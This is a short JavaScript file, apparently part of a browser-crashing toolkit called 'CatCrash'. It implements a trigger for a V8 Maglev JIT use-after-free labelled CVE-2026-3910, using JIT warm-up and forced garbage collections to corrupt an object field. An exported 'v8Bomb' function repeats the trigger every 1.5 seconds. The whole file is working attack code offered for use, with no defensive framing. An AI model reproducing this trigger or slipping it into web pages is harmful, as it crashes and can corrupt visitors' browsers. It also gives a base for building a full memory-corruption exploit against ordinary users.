(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function minorGc() {
        const junk = [];
        for (let i = 0; i < 0x10000; i++) junk.push(new ArrayBuffer(0x100));
        return junk.length;
    }

    function majorGc() {
        const a = [];
        for (let i = 0; i < 0x100; i++) a.push(new ArrayBuffer(0x100000));
        a.length = 0;
    }

    // CVE-2026-3910, maglev untags the phi and elides the write barrier on a field store
    function v8Uaf() {
        try {
            const o = { x: 1 };
            o.x = 'abc';

            function trigger(inc) {
                let inner = 0;
                for (let i = 0; i < 5; i++) {
                    inner += inc;
                }
                const outer = inner > 0 ? inner : 42;
                o.x = outer;
                return outer;
            }

            for (let i = 0; i < 200000; i++) trigger(1);
            majorGc();

            trigger(0x10000000);
            minorGc();

            const reads = [];
            for (let i = 0; i < 5; i++) {
                minorGc();
                try {
                    reads.push(String(o.x).slice(0, 40));
                } catch (e) {
                    reads.push('err');
                }
            }
            CC._v8 = reads;
        } catch (e) {}
    }

    CC.v8Bomb = function () {
        CC.try(v8Uaf);
        CC.every(1500, function () { CC.try(v8Uaf); });
    };
})();
